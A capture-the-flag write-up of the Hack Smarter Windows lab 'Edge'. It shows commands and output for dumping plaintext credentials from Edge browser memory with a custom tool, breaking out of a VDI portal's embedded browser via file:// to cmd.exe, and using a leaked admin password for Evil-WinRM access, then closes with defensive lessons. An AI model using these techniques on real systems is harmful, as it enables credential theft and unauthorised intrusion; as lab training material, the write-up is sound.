# Edge - Hack Smarter
December 23, 2026 · @Gh0ulH4x

| Property      | Value                         |
| ------------- | ----------------------------- |
| **Platform**  | Hack Smarter                  |
| **Name**      | Edge                          |
| **Target IP** | 10.1.212.128                  |
| **Domain**    | VantaraOps                    |
| **OS**        | Windows (Server, Build 26100) |

---
## Summary

Initial access to **Edge** was handed over as WinRM credentials for **`jmorris`** on the box `EC2AMAZ-RF8VAN5` (domain `VantaraOps`). From that foothold we compile a custom process-memory credential scraper, **edgeSnapper**, and run it against `msedge.exe` to snapshot the browser process and pull plaintext credentials out of memory — this surfaces creds for `jmorris`, `sburns`, and a service account, **`svc_vdi`**. `svc_vdi` turns out to be a VDI-facing account used to log into an internal Remmina/web portal; that portal's "support" link opens an embedded browser we abuse with a `file://` URI to reach the local filesystem and get command execution as `svc_vdi.VANTARAOPS`. From there, a leftover provisioning script (`putty.conf`) in `svc_vdi.VANTARAOPS\Documents` contains a hardcoded plaintext password for **`svc_vdi_mgmt`**, a local Administrator. We validate those creds with NetExec against RDP, confirm `Pwn3d!`, and drop into an Evil-WinRM shell as `svc_vdi_mgmt` — full local admin, full privilege set (`SeDebugPrivilege`, `SeImpersonatePrivilege`, `SeBackupPrivilege`/`SeRestorePrivilege`, etc.). From there it's a straight walk into `C:\Users\Administrator\Desktop` for `root.txt`. The host also exposed a set of internal shares (Production, Reports, Safety, Scripts) containing ITAR-flagged customer delivery schedules, production reports, safety incident logs, and an IT health-check script — reviewed post-root as evidence of business impact, contents redacted here.

---
## Initial Access

```Description
WinRM access as jmorris.EC2AMAZ-RF8VAN5 was provided as the starting point for this engagement. No credential for jmorris is disclosed in the engagement notes — access began directly from an authenticated Evil-WinRM session.
```

---
## 1 — Reconnaissance
```bash
PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
| rdp-ntlm-info:
|   Target_Name: VANTARAOPS
|   NetBIOS_Domain_Name: VANTARAOPS
|   NetBIOS_Computer_Name: VANTARAOPS
|   DNS_Domain_Name: VantaraOps
|   DNS_Computer_Name: VantaraOps
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-20T23:41:15+00:00
| ssl-cert: Subject: commonName=VantaraOps
| Issuer: commonName=VantaraOps
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-08T19:58:53
| Not valid after:  2027-06-09T19:58:53
|_ssl-date: TLS randomness does not represent time
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
| http-methods:
|_  Supported Methods: GET HEAD OPTIONS
|_http-server-header: Microsoft-HTTPAPI/2.0
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
```

> **Note:** `5985` (WinRM) and `3389` (RDP) both open, plus a self-signed cert naming `VantaraOps` — confirms the box is domain-joined (or was) to `VantaraOps`, consistent with the `VANTARAOPS` suffix seen on later local profiles (`svc_vdi.VANTARAOPS`, `svc_vdi_mgmt`).
### Initial Access
- The client wants you to do an "assumed breach" pentest, so they have provided you with starting credentials.
```
Username: jmorris
Password: Fabricat!on2024
```
- Shares
```bash
┌──(kali㉿kali)-[~/HackSmarter/Edge/Production]
└─$ cat *
Vantara Industries — Customer Delivery Schedule (Confidential)
[REDACTED — client-confidential customer names, contracts, and quantities]

ITAR NOTICE: These shipments may be subject to ITAR export controls.
Contact [REDACTED] before any re-export.
```
- Scripts
```bash
┌──(kali㉿kali)-[~/HackSmarter/Edge/Scripts]
└─$ cat *
@echo off
:: Vantara Industries — Workstation Health Monitor
:: Version 2.1 | IT Operations | Do not modify without change ticket
:: ScheduledTask: VANTARA\WorkstationHealthCheck
setlocal
set LOGDIR=\\%COMPUTERNAME%\VantaraOps\Logs
set LOGFILE=%LOGDIR%\healthcheck_%USERNAME%_%COMPUTERNAME%.log
net statistics workstation >> "%LOGFILE%" 2>&1
whoami >> "%LOGFILE%" 2>&1
net use Z: \\%COMPUTERNAME%\VantaraOps /persistent:no >> "%LOGFILE%" 2>&1
endlocal
```
- Evil-Winrm
```bash
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5> whoami /all

USER INFORMATION
----------------
User Name          SID
================== ==============================================
vantaraops\jmorris S-1-5-21-1528218548-1961715703-1402555335-1000

GROUP INFORMATION
-----------------
Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled


*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5> Get-Process

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    124       7     1688       8636              4352   0 AggregatorHost
    190      12    18904      21004              2860   0 amazon-ssm-agent
     42       6     1388       5164               892   0 fontdrvhost
     42       7     1628       5600               896   1 fontdrvhost
      0       0       60          8                 0   0 Idle
   1207      25     5444      24868               728   0 lsass
    244      15     3116      13200              3988   0 msdtc
   1526      57    59232     162744       4.23    712   1 msedge
    326      18    13280      34148       0.38   3612   1 msedge
    187      10     2792      12576       0.08   6756   1 msedge
    227      13     9380      24388       0.13   6888   1 msedge
    702     231   284200     240984              2980   0 MsMpEng
    206      37     4036      14012              6164   0 NisSrv
      0      13     3008      19024                96   0 Registry
    315      16     4492      29908       0.31   5700   1 RuntimeBroker
    603      11     4652      11464               704   0 services
    369      19     6180      39212       0.19   4920   1 ShellHost
    508      17     5860      35668       1.86   3936   1 sihost
     58       4     1132       1632               356   0 smss
    307      13     2924      14656                 8   0 svchost
    132       8     1492      10108       0.03   5932   1 svchost
    362      16     3776      19516              6176   0 svchost
    274      12     2504      15472              6856   0 svchost
    202      11     2896      12632              6876   0 svchost
   2070       0       40        168                 4   0 System
    217      21     3704      15388       0.11   4420   1 taskhostw
    198      12    11908      13388              3080   0 VantaraMonitor
    160      11     1436       9416               616   0 wininit
    275      12     2556      14272               632   1 winlogon
    984      29    57472      81532       0.95   4604   0 wsmprovhost

```
- Suspected Service - `VantaraMonitor`

>To take advantage of this behavior, we use **EdgeSnapper**, a tool developed by community member Dkob, which abuses the issue to extract the in-memory credentials.
---
## 2 — Credential Dumping via edgeSnapper (Process Memory Snapshot of msedge.exe)

With WinRM access as `jmorris.EC2AMAZ-RF8VAN5`, we write and cross-compile a custom tool, **`edgeSnapper`**, to snapshot the `msedge.exe` process and scrape credentials out of its frozen memory regions.

```bash
┌──(kali㉿kali)-[~/Music]
└─$ nano edgeSnapper.cpp

┌──(kali㉿kali)-[~/Music]
└─$ x86_64-w64-mingw32-g++ edgeSnapper.cpp -I. -o edgeSnapper.exe \
-static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
/usr/bin/x86_64-w64-mingw32-ld.bfd: cannot find  : No such file or directory
collect2: error: ld returned 1 exit status

┌──(kali㉿kali)-[~/Music]
└─$ x86_64-w64-mingw32-g++ edgeSnapper.cpp -o edgeSnapper.exe -static -static-libgcc -static-libstdc++ -ldbghelp -lpsapi
```

> **Trap:** the line-continuation backslash on the first build broke flag parsing under mingw — `-static` got mangled into a bare `static` token, which the shell then tried to resolve as a command. Dropping the multi-line form and compiling flat on one line fixed it.

```bash
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> upload /home/kali/Music/edgeSnapper.exe edgeSnapper.exe

Info: Uploading /home/kali/Music/edgeSnapper.exe to C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents\edgeSnapper.exe
Data: 3496008 bytes of 3496008 bytes copied
Info: Upload successful!

*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ./edgeSnapper.exe
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 3984

[*] Creating handle to process 3984
[+] Handle to process acquired!

[*] Attempting Process Snapshot...
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
------------------------------------------
Username/eMail: jmorris
Password:       JFH823*&%^&21jdsf823&$*sjksa812723
------------------------------------------
Username/eMail: sburns
Password:       [REDACTED]
------------------------------------------
Username/eMail: svc_vdi
Password:       [REDACTED]
------------------------------------------
Username/eMail: jmorris
Password:       1qazxsw2!QAZXSW@
------------------------------------------
Username/eMail: jmorris
Password:       Fabricat!on2025
```

This is the pivot point for the whole chain — **`svc_vdi`**'s dumped password is the credential that matters, since `jmorris`'s other dumped passwords don't lead anywhere further in this run.
We check what `svc_vdi` actually is before using it:
```bash
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> net user svc_vdi
User name                    svc_vdi
Full Name                    VDI Service Account
Comment                      Operations Portal Service Account
Account active               Yes
Account expires              Never
Password last set            5/9/2026 9:48:43 PM
Password expires             Never
Password required            No
User may change password     Yes
Last logon                   12/22/2026 9:26:49 PM
Local Group Memberships      *Remote Desktop Users *Users
Global Group memberships     *None
```

A VDI/Operations Portal service account in **Remote Desktop Users** — an obvious next hop toward the internal VDI web portal.

---

## 3 — VDI Web Portal → `file://` Local File Access (svc_vdi.VANTARAOPS)

Logging into the internal VDI portal through Remmina with `svc_vdi`'s creds, the login page exposes an **export button** and a **support link**. The support link spawns an embedded browser, and that embedded browser's address bar is not restricted to `http(s)://` — pointing it at a local `file://` URI reaches the underlying filesystem directly:

- Note
```Note
After hitting the web interface's login page, the support link opens a browser. That embedded browser can be pointed at file://C:/Windows/System32/cmd.exe, reaching the filesystem and giving code execution as svc_vdi.VANTARAOPS.
```
- This lands us a shell as `svc_vdi.VANTARAOPS`:
```bash
C:\Users\svc_vdi.VANTARAOPS\Downloads>whoami /all

USER INFORMATION
----------------
User Name          SID
================== ==============================================
vantaraops\svc_vdi S-1-5-21-1528218548-1961715703-1402555335-1001

GROUP INFORMATION
-----------------
Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
BUILTIN\Remote Desktop Users           Alias            S-1-5-32-555 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\REMOTE INTERACTIVE LOGON  Well-known group S-1-5-14     Mandatory group, Enabled by default, Enabled group

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

> **Why this works:** a "support" shortcut that opens a general-purpose embedded browser is effectively an unrestricted file picker if the browser honors `file://` URIs — classic VDI/kiosk breakout pattern.

---
## 4 — Enumerating `C:\Users` and Looted PuTTY Config (svc_vdi_mgmt creds)

```bash
PS C:\Users> dir

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/8/2026   5:31 PM                Administrator
d-----          5/8/2026   5:34 PM                jmorris
d-----          5/9/2026  11:19 AM                jmorris.EC2AMAZ-RF8VAN5
d-r---        11/20/2024  11:32 PM                Public
d-----          5/8/2026   5:26 PM                svc_vdi
d-----          5/9/2026  12:34 PM                svc_vdi.VANTARAOPS
d-----         5/10/2026   1:22 PM                svc_vdi_mgmt
```

`svc_vdi_mgmt`'s own profile folder is access-denied (`PS C:\Users\svc_vdi_mgmt> dir` → `Access to the path ... is denied.`), but `svc_vdi.VANTARAOPS\Documents` is readable and holds a leftover provisioning artifact:
```bash
PS C:\Users\svc_vdi.VANTARAOPS\Documents> type .\putty.conf
$session = "VDI-MGMT"

New-Item -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Force | Out-Null

Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name HostName     -Value "10.10.10.25"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Protocol     -Value "ssh"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PortNumber   -Value 22
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name UserName     -Value "svc_vdi_mgmt"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TerminalType -Value "xterm"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Compression  -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TryAgent     -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PingInterval -Value 30
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Password     -Value "[REDACTED]"

Write-Host "PuTTY session '$session' created."
```

A PowerShell script that provisions a saved PuTTY session, hardcoding a **plaintext password for `svc_vdi_mgmt`** right in the `Set-ItemProperty` call. The `HostName` it points at (`10.10.10.25`) is stale/unrelated to our target, but the credential itself is the useful part.

> **Lesson baked into this box:** provisioning scripts that "configure a saved session" with `-Name Password -Value "..."` are a standing credential leak the moment anyone with read access to the profile finds the file.

---
## 5 — Lateral Movement → svc_vdi_mgmt (Local Administrator)

We validate the looted credential against the target directly over RDP before touching WinRM:

```bash
┌──(kali㉿kali)-[~/Music]
└─$ nxc rdp '10.1.212.128' -u 'svc_vdi_mgmt' -p '[REDACTED]'
RDP         10.1.212.128    3389   VANTARAOPS       [*] Windows 10 or Windows Server 2016 Build 26100 (name:VANTARAOPS) (domain:VantaraOps) (nla:True)
RDP         10.1.212.128    3389   VANTARAOPS       [+] VantaraOps\svc_vdi_mgmt:[REDACTED] (Pwn3d!)
```

`Pwn3d!` — `svc_vdi_mgmt` is a local admin. We drop straight into Evil-WinRM with it:
```bash
┌──(kali㉿kali)-[~/Music]
└─$ evil-winrm -i '10.1.212.128' -u 'svc_vdi_mgmt' -p '[REDACTED]'

Evil-WinRM shell v3.9
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Documents>
```
- Privileges
```bash
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Documents> whoami /all

USER INFORMATION
----------------
User Name               SID
======================= ==============================================
vantaraops\svc_vdi_mgmt S-1-5-21-1528218548-1961715703-1402555335-1049

GROUP INFORMATION
-----------------
Group Name                                                    Type             SID          Attributes
============================================================= ================ ============ ===============================================================
NT AUTHORITY\Local account and member of Administrators group Well-known group S-1-5-114    Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                                        Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
Mandatory Label\High Mandatory Level                          Label            S-1-16-12288

PRIVILEGES INFORMATION
----------------------
Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled
```

Full local **Administrators** membership plus the whole high-value privilege set (`SeDebug`, `SeImpersonate`, `SeBackup`/`SeRestore`, `SeTakeOwnership`) — any one of these alone would be enough for a full takeover had the account not already been in `Administrators`.

---
## 6 — Domain Admin / root.txt
```bash
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt> cd ..
*Evil-WinRM* PS C:\Users> cd Administrator
*Evil-WinRM* PS C:\Users\Administrator> dir

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---          5/8/2026   5:15 PM                Contacts
d-r---         5/11/2026  11:30 AM                Desktop
d-r---          5/8/2026   5:15 PM                Documents
-a----          5/8/2026   5:19 PM          57141 a.ps1
-a----          5/8/2026   5:31 PM           1348 acl.psm1
-a----          5/8/2026   5:31 PM            505 config.psd1
-a----          5/8/2026   5:32 PM           1173 invoke-provision.ps1
-a----          5/8/2026   5:31 PM            858 users.psm1
-a----          5/8/2026   5:31 PM            542 vdi.psm1
```

The Administrator's home directory itself holds the provisioning modules (`vdi.psm1`, `users.psm1`, `acl.psm1`, `invoke-provision.ps1`) that almost certainly generated the whole `svc_vdi*` account chain we just walked through.
```bash
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         5/11/2026  11:30 AM             60 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
[REDACTED]
```

**root.txt:** `[REDACTED]`

---
## Flag

|Flag|Value|
|---|---|
|**root.txt**|`[REDACTED]`|

> **Note:** no `user.txt` on this box — the engagement starts with WinRM access already in hand, so there's no separate low-priv foothold flag.

---
## Attack Chain Summary

```text
WinRM (provided) — jmorris.EC2AMAZ-RF8VAN5
        │
        ▼
Compile + upload edgeSnapper.exe
        │  (process snapshot of msedge.exe)
        ▼
Creds dumped: jmorris / sburns / svc_vdi
        │
        ▼
Login as svc_vdi → internal VDI web portal (Remmina)
        │  "support" link → embedded browser
        ▼
file://C:/Windows/System32/cmd.exe
        │  code execution as svc_vdi.VANTARAOPS
        ▼
Documents\putty.conf → plaintext password for svc_vdi_mgmt
        │
        ▼
nxc rdp confirms svc_vdi_mgmt (Pwn3d!) → Evil-WinRM
        │  local Administrator, full privilege set
        ▼
C:\Users\Administrator\Desktop\root.txt
```

---
## Lessons Learned

- **Browser process memory is a credential store.** `edgeSnapper`'s snapshot-and-scan approach pulled five plaintext credential pairs straight out of a running `msedge.exe`, with no interaction needed beyond process access — a strong case for clearing saved form data and using a credential manager that doesn't keep plaintext resident in the browser process.
- **"Support" shortcuts that open a general browser are a sandbox escape waiting to happen.** Any embedded browser reachable from a locked-down VDI portal needs its URI schemes restricted — `file://` access alone was enough to reach `cmd.exe` and get code execution.
- **Provisioning scripts are a durable secrets leak.** `putty.conf` hardcoded a plaintext password into a `Set-ItemProperty` call meant to configure a saved session — anyone who can read the profile that ran it inherits the credential indefinitely, long after the provisioning step is done.
- **Service accounts should never inherit full local Administrators membership by default.** `svc_vdi_mgmt` carried the entire high-value privilege set (`SeDebug`, `SeImpersonate`, `SeBackup`/`SeRestore`, `SeTakeOwnership`) on top of outright Administrators membership — any one of those alone is typically a privesc primitive, so stacking all of them onto a service account multiplies the blast radius of any single leaked credential.

---
## Appendix A — Credentials and Hashes

|Account|Secret|Notes|
|---|---|---|
|`jmorris`|`Fabricat!on2024`|Provided starting credential (assumed-breach)|
|`jmorris`|`JFH823*&%^&21jdsf823&$*sjksa812723`|Dumped from msedge.exe memory via edgeSnapper|
|`jmorris`|`1qazxsw2!QAZXSW@`|Dumped from msedge.exe memory via edgeSnapper|
|`jmorris`|`Fabricat!on2025`|Dumped from msedge.exe memory via edgeSnapper|
|`sburns`|`[REDACTED]`|Dumped from msedge.exe memory via edgeSnapper|
|`svc_vdi`|`[REDACTED]`|Dumped from msedge.exe memory via edgeSnapper — used for VDI portal login|
|`svc_vdi_mgmt`|`[REDACTED]`|Plaintext in `putty.conf` (svc_vdi.VANTARAOPS\Documents) — local Administrator|

---
## Appendix B — Artifacts

|Artifact|Description|
|---|---|
|`edgeSnapper.cpp` / `edgeSnapper.exe`|Custom C++ tool that snapshots a target process (`msedge.exe`) via `dbghelp`/`psapi` and scans the frozen memory regions for credential-shaped strings. Cross-compiled with `x86_64-w64-mingw32-g++`, statically linked.|

---

_Writeup by **@Gh0ulH4x** — Edge (Hack Smarter)._
